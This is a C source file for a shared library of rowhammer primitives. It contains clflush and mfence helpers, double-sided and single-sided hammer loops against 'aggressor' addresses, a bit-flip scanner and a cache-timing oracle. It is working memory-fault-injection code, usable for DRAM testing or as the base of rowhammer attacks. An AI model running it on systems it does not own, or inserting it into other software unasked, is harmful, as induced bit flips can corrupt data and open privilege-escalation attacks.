/*
 * hammer_core.c — low-level rowhammer primitives
 *
 * Compiled as a shared library (.so) and called from Python via ctypes.
 * Handles: clflush, double-sided hammer loop, timing measurement.
 *
 * Build:
 *   gcc -O2 -shared -fPIC -o hammer_core.so hammer_core.c
 */

#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <stdio.h>

/* ── Cache flush ────────────────────────────────────────────────────── */

void clflush_addr(volatile void *addr) {
#if defined(__x86_64__) || defined(__i386__)
    asm volatile("clflush (%0)" :: "r"(addr) : "memory");
#else
    /* ARM: use DC CIVAC or just membarrier — best-effort */
    asm volatile("" ::: "memory");
#endif
}

void mfence(void) {
    asm volatile("mfence" ::: "memory");
}

/* ── Core hammer loop ───────────────────────────────────────────────── */

/*
 * double_sided_hammer:
 *   aggressor_a, aggressor_b — pointers into the mmap'd buffer
 *   iterations               — number of access pairs
 *
 * Returns: wall-clock ns elapsed.
 */
uint64_t double_sided_hammer(volatile uint8_t *aggressor_a,
                              volatile uint8_t *aggressor_b,
                              uint64_t iterations)
{
    struct timespec t0, t1;
    clock_gettime(CLOCK_MONOTONIC, &t0);

    for (uint64_t i = 0; i < iterations; i++) {
        *aggressor_a;                    /* read aggressor A */
        *aggressor_b;                    /* read aggressor B */
        clflush_addr(aggressor_a);       /* evict from cache */
        clflush_addr(aggressor_b);
        mfence();                        /* serialise memory ops */
    }

    clock_gettime(CLOCK_MONOTONIC, &t1);

    uint64_t ns = (uint64_t)(t1.tv_sec  - t0.tv_sec)  * 1000000000ULL
                + (uint64_t)(t1.tv_nsec - t0.tv_nsec);
    return ns;
}

/*
 * single_sided_hammer — for targets where only one aggressor is known.
 */
uint64_t single_sided_hammer(volatile uint8_t *aggressor,
                              uint64_t iterations)
{
    struct timespec t0, t1;
    clock_gettime(CLOCK_MONOTONIC, &t0);

    for (uint64_t i = 0; i < iterations; i++) {
        *aggressor;
        clflush_addr(aggressor);
        mfence();
    }

    clock_gettime(CLOCK_MONOTONIC, &t1);

    return (uint64_t)(t1.tv_sec  - t0.tv_sec)  * 1000000000ULL
         + (uint64_t)(t1.tv_nsec - t0.tv_nsec);
}

/*
 * scan_for_flips:
 *   base     — start of victim region
 *   length   — byte length to scan
 *   expected — expected byte value (0x00 or 0xFF)
 *   flips    — caller-allocated array for (offset, got) pairs; size 2*max_flips
 *   max_flips
 *
 * Returns: number of bit flips found.
 */
uint64_t scan_for_flips(volatile uint8_t *base,
                         uint64_t length,
                         uint8_t expected,
                         uint64_t *flips,
                         uint64_t max_flips)
{
    uint64_t count = 0;
    for (uint64_t i = 0; i < length && count < max_flips; i++) {
        uint8_t val = base[i];
        if (val != expected) {
            flips[count * 2    ] = i;
            flips[count * 2 + 1] = (uint64_t)val;
            count++;
        }
    }
    return count;
}

/* ── Memory timing (cache hit/miss oracle) ──────────────────────────── */

/*
 * time_access_ns: measures nanoseconds to read one address.
 * Cache miss (DRAM hit) ~ 100–200 ns; cache hit ~ 1–5 ns.
 */
uint64_t time_access_ns(volatile uint8_t *addr) {
    struct timespec t0, t1;
    clflush_addr(addr);
    mfence();
    clock_gettime(CLOCK_MONOTONIC, &t0);
    (void)*addr;
    mfence();
    clock_gettime(CLOCK_MONOTONIC, &t1);
    return (uint64_t)(t1.tv_sec  - t0.tv_sec)  * 1000000000ULL
         + (uint64_t)(t1.tv_nsec - t0.tv_nsec);
}
